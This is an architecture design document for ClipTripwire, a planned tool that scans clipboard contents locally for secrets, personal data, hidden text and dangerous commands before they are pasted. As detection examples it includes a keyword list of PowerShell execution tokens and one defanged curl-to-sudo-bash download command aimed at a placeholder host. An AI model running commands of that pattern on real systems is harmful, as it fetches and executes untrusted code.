# Architecture

This document describes how ClipTripwire will be built. None of it exists yet. It is written before the code so that the privacy rules in [PRIVACY.md](../PRIVACY.md) and [AGENTS.md](../AGENTS.md) shape the design, rather than being retrofitted.

Anything marked **Approval needed** is a network call, permission, dependency or storage decision that the maintainer must sign off before it is built. Each one has an ID (D1, D2, …) that matches the [decision register](#decision-register) at the end.

The companion document is [threat-model.md](threat-model.md).

---

## 1. Shape of the system

One detection engine, written once, used by every surface:

| Surface | Stage | Where the engine runs |
| --- | --- | --- |
| Web playground | 1 | In the browser tab, in a Web Worker |
| Chrome extension | 1 | In the content script of the page you are pasting into |
| Windows tray app | 2 | In the desktop process, through an embedded JavaScript engine |

The engine takes text and returns findings. It has no user interface, no storage and no network access. Each surface is a thin shell that gets text from somewhere, calls the engine, shows the findings and acts on the user's choice.

## 2. Monorepo structure

```
ClipTripWire/                 ← repository root
├─ packages/
│  └─ core/                   detector engine, rule packs, remedies
│     ├─ src/
│     │  ├─ scan.ts           entry point: scan(), applyRemedy()
│     │  ├─ engine/           rule runner, budgets, span handling
│     │  ├─ validators/       built-in checks: luhn, mod97, entropy, shell tokeniser…
│     │  └─ remedies/         redact, defang, clean
│     ├─ rules/               rule packs as JSON (data, not code)
│     │  ├─ commands.json
│     │  ├─ hidden-text.json
│     │  ├─ secrets.json
│     │  └─ pii.json
│     ├─ fixtures/            synthetic positive and negative examples per rule
│     └─ test/
├─ apps/
│  ├─ web/                    playground (static HTML, CSS, one bundled script)
│  ├─ extension/              Chrome Manifest V3 extension
│  └─ desktop/                Windows tray app (Stage 2, not created until then)
├─ tools/
│  ├─ eval/                   corpus runner and false-positive report
│  └─ checks/                 build-time guards: no-network, regex safety, fixture hygiene
├─ eval/
│  └─ corpus/                 synthetic risky and benign clips for evaluation
├─ ClipTripWire/              landing page, published to GitHub Pages (unchanged)
└─ docs/
```

Rules for the layout:

- `packages/core` depends on nothing at runtime. No npm packages, no DOM, no Node.js APIs, no `fetch`. It is plain ES2022 so it runs in a browser, an extension content script, a Web Worker and a small embedded engine on Windows.
- Apps depend on `packages/core`. Core never imports from an app.
- Rule packs live next to the engine and ship inside each build. They are never fetched at runtime.
- `apps/desktop` is not created until Stage 2 starts.

> **Approval needed (D1):** core written in TypeScript and compiled to plain JavaScript, with no runtime dependencies.
>
> **Approval needed (D2):** development tooling: pnpm workspaces, the TypeScript compiler, esbuild for bundling and Node's built-in `node:test` runner. These are dev-only; none ship to users. Each adds supply-chain surface (see the threat model, section T4).
>
> **Approval needed (D3):** where the playground is published. Recommended: build `apps/web` into `ClipTripWire/play/` so it is served at `prashdev.github.io/ClipTripWire/play/` next to the landing page, through the existing gh-pages workflow.

## 3. Detector core API

### 3.1 Entry points

```ts
// packages/core/src/scan.ts

export function scan(input: ScanInput, options?: ScanOptions): ScanResult;

export function applyRemedy(
  text: string,
  findings: Finding[],
  remedy: RemedyKind,
): RemedyResult;

export const rulePacks: readonly RulePackInfo[];   // id, version, rule count
```

Both functions are pure and synchronous. Same input, same output, no side effects, nothing kept between calls. The caller owns the text and decides how long it lives.

### 3.2 Input

```ts
interface ScanInput {
  text: string;            // the clip, as plain text
  html?: string;           // the text/html flavour, if the surface has one (see 3.5)
  context?: ScanContext;
}

interface ScanContext {
  surface: "playground" | "extension" | "desktop";
  destination?: "terminal" | "ai-chat" | "issue-tracker" | "chat" | "unknown";
  previous?: { text: string; ageMs: number };   // last clip, for address-swap checks
}

interface ScanOptions {
  packs?: string[];          // default: all bundled packs
  disabledRules?: string[];
  budgetMs?: number;         // default 50; see section 9
  maxChars?: number;         // default 262 144; see section 9
}
```

`destination` is a hint the surface works out locally, for example from the page's hostname in the extension. It changes severity, for instance a shell command matters more when the destination is a terminal, and it never leaves the engine.

### 3.3 Output

```ts
interface ScanResult {
  status: "complete" | "partial" | "skipped";
  findings: Finding[];
  coverage: {
    charsScanned: number;
    charsTotal: number;
    rulesRun: string[];      // rule IDs that actually ran
    rulesSkipped: string[];  // with reason codes, e.g. budget, size
  };
  durationMs: number;
}
```

`status` is the thing that stops a partial check looking like a clean one:

- `complete`: every enabled rule ran over all of the text.
- `partial`: the size cap or time budget cut the scan short. The UI must say what was not checked.
- `skipped`: the clip was over the hard limit and was not scanned at all.

No surface may show a "no findings" message unless `status` is `complete`.

### 3.4 Finding format

```ts
interface Finding {
  ruleId: string;            // "secret.aws-access-key-id"
  packId: string;            // "secrets"
  packVersion: string;       // "0.1.0"
  category: "command" | "hidden-text" | "secret" | "pii" | "link" | "swap";
  severity: "info" | "low" | "medium" | "high";
  confidence: "low" | "medium" | "high";
  title: string;             // "Cloud access key"
  explanation: string;       // plain en-GB, from the rule pack
  spans: Span[];             // where in the text it matched
  facts: Fact[];             // non-sensitive evidence, e.g. { kind: "luhn-valid" }
  remedies: RemedyKind[];    // which remedies make sense for this finding
  sensitive: boolean;        // true for secrets and PII: drives history exclusion and masking
}

interface Span {
  start: number;             // UTF-16 code unit offset, inclusive
  end: number;               // exclusive
  role: "match" | "context"; // the hit itself, or surrounding text that explains it
  label?: string;            // "secret key", "hidden instruction"
}

type RemedyKind = "redact" | "defang" | "clean" | "remove-lines";
```

A finding **never contains the matched text**. It holds offsets into the text the caller already has. This has three effects:

1. Findings can be logged, counted and put in test reports without copying a secret anywhere. This is the only form of finding that may appear in a log, as rule ID and offsets.
2. The UI highlights by slicing the original text it already holds in memory.
3. Error and telemetry paths cannot leak clip content by serialising a finding.

`facts` follow the same rule. They may say "passes Luhn check", "41 invisible characters" or "decodes to a PowerShell command", but never quote content.

Spans are UTF-16 offsets because both JavaScript strings and Windows `CF_UNICODETEXT` are UTF-16, so the desktop app can use them unchanged. The engine guarantees that spans never split a surrogate pair. The UI widens a highlight to whole grapheme clusters when drawing it.

### 3.5 Plain text and HTML

When you copy from a web page, the clipboard often holds two versions: `text/plain` and `text/html`. A rich editor pastes the HTML one. Hidden content, such as a `display:none` span or white text, can exist in the HTML and not in the plain text.

When a surface has the HTML version, it passes it in `html`. The engine extracts all text from it, including text that would be hidden when rendered, using a small tokeniser rather than a DOM. It then reports anything present in the HTML but missing from the plain text as a `hidden-text` finding. Spans for these findings point into the extracted HTML text and carry `label: "html-only"`.

## 4. Rule-pack format

Rule packs are JSON. They are data, not code: a rule can choose from a fixed set of matchers and validators built into the engine, but it cannot run its own logic. A contributed rule can therefore be reviewed by reading it, and a bad rule can make the engine produce a wrong finding, but it cannot make the engine do anything else.

```json
{
  "schema": 1,
  "pack": "secrets",
  "version": "0.1.0",
  "rules": [
    {
      "id": "secret.aws-access-key-id",
      "category": "secret",
      "severity": "high",
      "confidence": "high",
      "title": "Cloud access key",
      "explanation": "This looks like an AWS access key ID. On its own it identifies an account; next to its secret key it is a working login.",
      "match": {
        "type": "regex",
        "pattern": "\\b(?:AKIA|ASIA)[A-Z0-9]{16}\\b"
      },
      "validators": [],
      "boost": [
        { "when": "nearby", "rule": "secret.aws-secret-access-key", "within": 400, "severity": "high" }
      ],
      "remedies": ["redact", "remove-lines"],
      "sensitive": true,
      "fixtures": {
        "positive": "fixtures/secrets/aws-access-key-id.pos.txt",
        "negative": "fixtures/secrets/aws-access-key-id.neg.txt"
      }
    }
  ]
}
```

### 4.1 Matcher types

| `match.type` | What it does | Example rule |
| --- | --- | --- |
| `regex` | A restricted regular expression (see 4.3) | Key formats, card number shapes |
| `codepoints` | Ranges of Unicode code points, with a minimum run length | Zero-width characters, tag characters, bidi controls |
| `keywords` | A set of literal tokens, optionally case-insensitive | `iex`, `Invoke-Expression`, `-EncodedCommand` |
| `builtin` | A named detector implemented in the engine | `shell-pipeline`, `url-lookalike`, `wallet-address`, `html-hidden-text` |

### 4.2 Validators

Validators run on a candidate match and can reject it or add a `fact`. They are a fixed list in `packages/core/src/validators/`: `luhn`, `iban-mod97`, `min-entropy`, `base64-decodes-to-script`, `domain-is-punycode`, `mixed-script` and so on. Adding a validator is a code change with its own review. Adding a rule that uses existing validators is a data change.

### 4.3 Regex restrictions

Rule regexes run on text an attacker may control, so a slow regex is an attack (see threat model T1.5). Pack regexes are restricted to a subset that runs in linear time:

- no backreferences, lookbehind or nested quantifiers such as `(a+)+`;
- every quantifier bounded where possible (`{16}`, `{20,64}`) rather than `+` or `*`;
- `tools/checks/regex-safety` rejects a pack that breaks these rules at build time, and runs each pattern against generated worst-case inputs with a time limit.

### 4.4 Versioning

Each pack has a semantic version. A change that can add findings on text that previously had none, or remove them, is a minor version bump and must come with an updated evaluation report (section 10). Packs are bundled at build time. There is no runtime update channel.

> **Approval needed (D4):** no remote rule-pack updates. New rules reach users only through a normal release of each app. The alternative, fetching packs at runtime, is a network call and a way to change behaviour without a release, and is not recommended.

## 5. Explaining, highlighting and offering a safer paste

Every surface follows the same pattern when a scan has findings:

1. **Say what fired.** Show `title`, and `explanation` in plain words. Show the rule ID in small text so people can report it.
2. **Show where.** Highlight each `match` span in the clip. For `sensitive` findings, the highlight is **masked by default**: the first four characters and a count, for example `wJal••••••• (40 characters)`, with a control to reveal it. This stops the warning itself putting a secret on screen during a screen share.
3. **Show what was checked.** If `status` is not `complete`, say which part was not checked and why.
4. **Offer choices.** Always *Cancel* and *Paste anyway*. Then each remedy listed in the findings, previewed as a diff before it is used.

### 5.1 Remedies

```ts
interface RemedyResult {
  text: string;               // the new clip
  changes: { start: number; end: number; replacement: string; ruleId: string }[];
  rescan: ScanResult;         // the new text, scanned again
}
```

| Remedy | What it does | Example |
| --- | --- | --- |
| `redact` | Replaces each match span with a fixed placeholder naming the rule | `AWS_SECRET_ACCESS_KEY=[redacted: aws-secret-access-key]` |
| `defang` | Makes commands and links inert but readable: comments out command lines, rewrites `https://` to `hxxps://` and `.` in domains to `[.]` | `# curl -fsSL hxxps://get-fix[.]example[.]invalid/install.sh \| sudo bash` |
| `clean` | Removes invisible characters (zero-width, tag characters, bidi controls) and, for HTML-only text, drops it | `Looks good to me. Small nit on line 12…` |
| `remove-lines` | Drops whole lines that contain a match | The two `export` lines removed from a terminal paste |

Rules for remedies:

- Redaction never keeps a partial secret. No "last four characters" in redacted output.
- `applyRemedy` always rescans its output and returns the result. The UI shows that rescan, so the user can see whether the cleaned version is actually clean.
- Remedies are idempotent: applying one twice gives the same text as applying it once.
- Homoglyphs are flagged but never auto-replaced, because guessing the "intended" character can change meaning.

### 5.2 Severity and interruption

| Severity | Playground | Extension | Desktop |
| --- | --- | --- | --- |
| high | Shown | Paste paused, choice required | Notification with actions |
| medium | Shown | Paste paused, choice required (user can lower to badge) | Notification |
| low | Shown | Badge only, paste goes through | Tray icon change only |
| info | Shown | Not shown | Not shown |

## 6. Data flow

### 6.1 Diagram

```mermaid
flowchart LR
  subgraph DEVICE["Your device (trust boundary)"]
    direction LR
    CB[("System clipboard")]
    subgraph SURF["Surface: playground tab, extension content script or tray app"]
      IN["Get text<br/>(paste event, textarea or clipboard listener)"]
      CORE["packages/core<br/>scan() / applyRemedy()<br/>pure, no I/O"]
      UI["Warning UI<br/>(masked highlights, choices)"]
    end
    DEST["Destination<br/>(the page or app you paste into)"]
    SET[("Settings<br/>rule toggles, per-site switches<br/>no clip content")]
    CB --> IN --> CORE --> UI
    UI -->|"your choice:<br/>original, remedied or nothing"| DEST
    UI -.->|"rule IDs, toggles only"| SET
  end

  GHP["GitHub Pages<br/>(static files)"]
  CWS["Chrome Web Store<br/>(extension updates)"]
  GHP -->|"HTML, CSS, JS<br/>download only"| SURF
  CWS -->|"signed update package<br/>download only"| SURF
```

### 6.2 What the diagram shows

The only arrows that cross the device boundary point **inwards**: the playground's static files and extension updates arriving. No arrow carries clip content outwards. There is no arrow to an API, a model, an analytics service or a ClipTripwire server, because none of those exist.

Clip content touches exactly three things: the surface that read it, the engine, and the destination you chose. Settings never contain clip content.

The destination receives the clip because you pasted it there. That is the user's decision, not ClipTripwire's, and it is the same as without ClipTripwire.

### 6.3 How this is enforced, not just promised

A diagram is a claim. These checks make it hard to break without noticing:

| Check | What it catches |
| --- | --- |
| `tools/checks/no-network` scans the built bundles of `packages/core`, the content script and the playground for `fetch`, `XMLHttpRequest`, `WebSocket`, `EventSource`, `navigator.sendBeacon`, `importScripts` and dynamic `import()` of URLs. The build fails on any match outside an allowlist, which is empty today. | A network call added by a contributor or a dependency |
| Core test harness replaces all network globals with functions that throw | A network call that slipped past the static check |
| Playground ships with a Content Security Policy in a `<meta>` tag: `default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self' data:; connect-src 'none'; form-action 'none'; base-uri 'none'`. GitHub Pages cannot set response headers, so a meta tag is the only option; it does not support `frame-ancestors`. | The browser itself refuses any outbound connection from the page |
| Extension pages (popup, options) use the CSP `default-src 'self'; connect-src 'none'` in the manifest | The same, for extension pages |
| Canary test: a fixture contains a unique marker string; tests run every surface with debug logging on and fail if the marker appears in any log, error or stored setting | Clip content leaking into logs, errors or storage |

The content script runs in the page's origin, so the extension's CSP does not cover it. The static no-network check and the canary test are what protect it.

## 7. Chrome extension

### 7.1 Constraints that shape the design

- **No background clipboard monitoring.** Manifest V3 extensions have no reliable way to watch the system clipboard. The service worker is short-lived and has no DOM. `navigator.clipboard.readText()` needs a focused document and user activation. The extension checks text at the moment you paste into a web page, and when you ask it to. It does not try to work around this.
- **Decide synchronously.** A `paste` event handler must call `preventDefault()` before it returns, or the page receives the text. So the content script runs the engine synchronously, inside the paste handler, with a tight budget (section 9). If the budget runs out before the check finishes, it pauses the paste and finishes the check rather than letting it through unchecked.
- **Re-inserting text.** After the user chooses, the extension inserts the chosen text into the focused field: `setRangeText` for `<input>` and `<textarea>`, and `document.execCommand("insertText")` for `contenteditable`. Some editors draw their own text and ignore both. For those, the extension puts the chosen text on the clipboard (`navigator.clipboard.writeText`, allowed because the user just clicked) and asks the user to paste again. That second paste is not checked twice.
- **Pages see the paste anyway.** The page you paste into receives whatever you choose to paste. The extension protects against pasting the wrong thing, not against the page you deliberately pasted into.
- **Drag and drop** is a separate event (`drop`) and is out of scope for the first release.

### 7.2 Minimum permissions

| Permission | Why | Warning Chrome shows |
| --- | --- | --- |
| `storage` | Settings: which rules are on, which sites are enabled | None |
| `activeTab` | Run a one-off check in the current tab when you click the toolbar button | None |
| `scripting` | Inject the content script into sites you have enabled | None on its own |
| `optional_host_permissions: ["https://*/*", "http://*/*"]` | Requested **at runtime, per site**, when you turn ClipTripwire on for that site, or for all sites if you choose | "Read and change your data on [site]", shown only when you grant it |

Not requested, ever, without a separate decision:

- `clipboardRead`. Chrome shows the warning "Read data you copy and paste", and the paste event already provides the text.
- `<all_urls>` or any host permission at install time.
- `tabs`, `history`, `webRequest`, `cookies`, `downloads`, `nativeMessaging`.
- `storage.sync`. It syncs settings through your Google account. Settings use `chrome.storage.local` only.

> **Approval needed (D5):** permission model. Recommended: `storage`, `activeTab`, `scripting`, and optional per-site host permissions granted at runtime. The alternative, a content script on all sites from install, would protect more pastes by default but shows the broadest warning Chrome has and makes a compromised update far more damaging (threat model T3).
>
> **Approval needed (D6):** extension settings stored in `chrome.storage.local`: enabled rules, per-site switches, severity preferences. No clip content, no history.

### 7.3 Other extension rules

- The warning UI lives in a closed shadow root, so page styles cannot break it and page scripts cannot read it through `element.shadowRoot`.
- Clip content is never written to the DOM outside that shadow root, never put in an attribute and never sent with `postMessage`.
- The content script does not message clip content to the service worker. Everything happens in the content script.
- No remote code. Manifest V3 forbids it anyway, and the CSP blocks it.

## 8. Windows tray app (Stage 2)

The same `packages/core` bundle runs in the desktop app unchanged. That is the reason core is plain ES2022 with no DOM and no Node.js APIs.

### 8.1 How text reaches the engine

- Register with `AddClipboardFormatListener` and handle `WM_CLIPBOARDUPDATE`. No polling.
- Before reading anything, check for the formats other apps use to opt out: `ExcludeClipboardContentFromMonitorProcessing` and `Clipboard Viewer Ignore`. If either is present, do not read the clip at all.
- Read `CF_UNICODETEXT`, and `HTML Format` if present (section 3.5).
- Keep the previous clip in memory only, for address-swap detection, and discard it after a short window (initially 60 seconds). It is never written to disk.

### 8.2 What it can and cannot do

The desktop app sees the clip when you **copy**, not when you paste, because Windows has no hook to intercept a paste in another app. So it warns at copy time, with a notification offering *Redact*, *Defang*, *Clean* or *Clear clipboard*. Choosing one replaces the clipboard content. When ClipTripwire writes a sensitive clip back, it sets `CanIncludeInClipboardHistory = 0` and `CanUploadToCloudClipboard = 0`.

It cannot remove the original from Windows clipboard history if that was already recorded when you copied. The notification will say so, and can offer a button to clear Windows clipboard history, which only runs when you press it.

### 8.3 Shell and engine choice

To be decided at the start of Stage 2, with a written comparison of binary size, memory, startup time and how auditable each is. Candidates:

- a Rust shell embedding a small JavaScript engine (for example QuickJS) to run core;
- Tauri, running core in a hidden WebView2 window;
- .NET, with an embedded JavaScript engine.

> **Approval needed (D7):** desktop shell and runtime. Recommended: defer until Stage 2. Keeping core free of DOM and Node.js APIs preserves all three options.
>
> **Approval needed (D8):** desktop clip history. Recommended: off by default. When turned on, kept in memory only for the first release, with sensitive clips excluded. Writing history to disk, which would need encryption at rest such as Windows DPAPI, is a separate later decision.
>
> **Approval needed (D9):** desktop update checks. Recommended: none in the first desktop release. Users update by downloading from GitHub Releases. If added later, it would be opt-in and send only the app version to the GitHub Releases API.
>
> **Approval needed (D10):** Windows code signing. An unsigned installer triggers SmartScreen warnings and is easier to tamper with. Signing needs a certificate or a signing service, with an ongoing cost.

## 9. Performance limits

Clips are usually small, but an attacker, or an accident like copying a whole log file, can make them very large. All numbers below are **initial targets**, to be measured in Stage 0 and adjusted. None of them has been measured yet.

| Limit | Initial target | What happens at the limit |
| --- | --- | --- |
| Typical clip (under 10 KB) | Scan in under 5 ms on a mid-range laptop | n/a |
| Synchronous budget in the extension's paste handler | 50 ms | Pause the paste, finish the check, then offer choices |
| Full-rule scan size (`maxChars`) | 262 144 UTF-16 code units (256 Ki) | Regex rules stop there; `status: "partial"` |
| Cheap linear checks (invisible characters, bidi, command keywords) | Run over the whole clip up to the hard limit | n/a |
| Hard limit | 2 097 152 code units (2 Mi) | No scan; `status: "skipped"`; UI says "too large to check" |
| Per-scan time limit (playground Web Worker, desktop) | 250 ms | Worker stopped; `status: "partial"` with the rules that did not finish |

Design points:

- Rules run cheapest first: code-point scans, then keywords, then regexes, then validators. If the budget runs out, the cheap checks with the highest value have already run.
- The playground runs the engine in a Web Worker so the page never freezes and a runaway scan can be stopped with `terminate()`.
- The extension cannot easily start a Worker from a content script, because the page's origin applies. So it relies on the regex restrictions (section 4.3), the size caps and the time budget checks between rules. Within a single rule, linear-time regexes are what keep it bounded.
- A padded clip, with a payload after the full-scan limit, is reported as `partial`, never as clean. The command and invisible-character checks still cover the whole clip up to the hard limit.

## 10. Testing and evaluation

All test data is synthetic, under the rules in [AGENTS.md](../AGENTS.md#test-fixtures). No real secrets, real personal data, scraped code or live malicious commands, including revoked or defanged real ones.

### 10.1 Rule tests

Every rule ships with a positive fixture (text it must flag, with the expected spans) and a negative fixture (near-misses it must not flag). The rule tests check:

- every positive fixture produces the expected finding, with spans on the right characters;
- no negative fixture produces that rule's finding;
- spans are in bounds and never split a surrogate pair;
- each listed remedy, applied to the positive fixture, removes the finding on rescan;
- each remedy is idempotent.

A pack that adds a rule without both fixtures fails the build.

### 10.2 Fixture hygiene

`tools/checks/fixtures` runs in CI and fails if a fixture:

- lacks the `SYNTHETIC` header comment;
- has an email or URL outside `example.com`, `example.org`, `example.net`, `.example`, `.test` or `.invalid`;
- has a card number that is not on the allowlist of payment providers' published test numbers;
- has a UK National Insurance number without the reserved `QQ` prefix;
- has a secret-shaped string that is not a vendor-documented example, or that is not assembled at test time from parts. Assembly is used for formats that would trip GitHub push protection; the file says so in a comment.

> **Approval needed (D11):** run an open-source secret scanner (for example gitleaks) in CI over the whole repository, pinned to a specific version, as a second line of defence against a real secret being committed. It is a CI-only dependency and never ships to users.

### 10.3 Evaluation corpus

`eval/corpus/` holds two sets:

- **risky/**: synthetic clips each of which should trip at least one rule, labelled with the expected rule IDs. It covers every category, plus evasion attempts such as commands split across lines, `-EncodedCommand` with base64, mixed-script lookalikes and payloads padded past the size limits.
- **benign/**: ordinary clips that should trip nothing: code written for this project or generated, prose written for the corpus, CSV and JSON with generated data, log lines, UUIDs, git hashes, base64 of random bytes, minified JavaScript, URLs on reserved domains, and non-Latin text such as Arabic, Hebrew, Hindi, Japanese and emoji with joiners. The last group matters because right-to-left text and emoji legitimately use some of the characters the hidden-text rules look for.

Nothing goes into the corpus from the open web. Scraped code can carry real secrets and has its own licence.

### 10.4 Metrics and the false-positive budget

`tools/eval` runs every pack over the corpus and writes a report (Markdown and JSON) with, per rule and per category:

- **recall**: share of risky clips where the expected rule fired;
- **false-positive rate**: findings per 1,000 benign clips, split by severity;
- **span accuracy**: whether highlights land on the expected characters;
- timing: median and 99th percentile scan time.

The report is committed with each pack version change, so reviewers can see the effect of a rule change in the diff.

CI fails if:

- any risky clip that used to be caught is no longer caught, unless the change says why;
- the high-severity false-positive rate on the benign corpus goes over the budget.

> **Approval needed (D12):** the initial false-positive budget. Recommended starting point: at most 1 high-severity finding and at most 5 findings of any severity per 1,000 benign clips. Revisit at the end of Stage 0 with real numbers.

A low false-positive rate on our own corpus does not prove a low rate in real use, because the corpus is written by the same people who wrote the rules. Stage 1 adds an issue template for reporting false positives with a synthetic reproduction, and reported cases go into the benign corpus.

### 10.5 Other tests

- **Fuzzing:** random and adversarial strings, including very long runs, deep nesting, unpaired surrogates and every invisible code point, checked for crashes, time-budget breaches and out-of-bounds spans.
- **No-network and canary tests:** see section 6.3.
- **Extension end-to-end:** a headless browser test that pastes synthetic fixtures into local test pages, with `<input>`, `<textarea>` and `contenteditable`, and checks that the paste is paused, the masked highlight shows, and each choice inserts the right text.

## 11. Network, permission, dependency and storage inventory

Everything ClipTripwire does or might do that crosses the device boundary, asks for a permission, adds a dependency or stores data. Anything not listed here is not allowed.

### Network

| Call | Status | Carries clip content? |
| --- | --- | --- |
| Loading the landing page and playground from GitHub Pages | Exists for the landing page; playground pending D3 | No |
| Chrome Web Store extension updates | Inherent to the store | No |
| Desktop update check | Not planned (D9) | No |
| Send-to-device transfer or relay | Stage 3, separate design and approval | Yes, end-to-end encrypted |
| Remote rule-pack updates | Not recommended (D4) | No |
| Crash reporting or usage counts | Not recommended (D13) | Must not |
| Link reputation or secret-validity lookups | **Never.** Would send clip content off the device | — |

### Permissions

Extension: `storage`, `activeTab`, `scripting`, and optional per-site host permissions (D5). Desktop: none beyond a normal user process; no administrator rights.

### Dependencies

Runtime: none in `packages/core` (D1). Dev and CI: pnpm, TypeScript, esbuild, `node:test`, a headless browser for extension tests, and a secret scanner (D2, D11). Desktop runtime: pending D7. Every dependency is pinned in a lockfile and reviewed before it is added (threat model T4).

### Storage

| What | Where | Contains clip content? |
| --- | --- | --- |
| Extension settings | `chrome.storage.local` | No (D6) |
| Playground settings | Nothing stored. No `localStorage`, no cookies | No |
| Desktop settings | A local settings file in the user's profile | No |
| Desktop clip history | Off by default; memory only when on (D8) | Yes, excluding sensitive clips |
| Previous clip for swap detection | Memory only, 60 seconds | Yes, never on disk |

## Decision register

| ID | Decision | Recommendation |
| --- | --- | --- |
| D1 | Core language and runtime dependencies | TypeScript compiled to plain ES2022; zero runtime dependencies |
| D2 | Dev tooling | pnpm, TypeScript, esbuild, `node:test` |
| D3 | Playground hosting | Build into `ClipTripWire/play/` on the existing GitHub Pages site |
| D4 | Remote rule-pack updates | No; ship packs only with releases |
| D5 | Extension permissions | `storage`, `activeTab`, `scripting`, optional per-site host permissions; no `clipboardRead` |
| D6 | Extension settings storage | `chrome.storage.local` only; never `storage.sync` |
| D7 | Desktop shell and runtime | Defer to Stage 2 with a written comparison |
| D8 | Desktop clip history | Off by default; memory only when on; disk later and separately |
| D9 | Desktop update checks | None in the first desktop release |
| D10 | Windows code signing | Get a signing route in place before the first public desktop release |
| D11 | Secret scanner in CI | Yes, pinned version, CI only |
| D12 | False-positive budget | ≤1 high-severity and ≤5 total per 1,000 benign clips, revisited after Stage 0 |
| D13 | Crash reporting and telemetry | None |
| D14 | Pin GitHub Actions to commit SHAs (see threat model T4) | Yes, including the existing Pages workflow |
| D15 | Account and repository protection (threat model T4) | Two-factor authentication on GitHub and the Chrome Web Store; branch protection on `main` |
| D16 | Reproducible builds and attestations (threat model T4) | Yes, hashes and GitHub artifact attestations for every release |
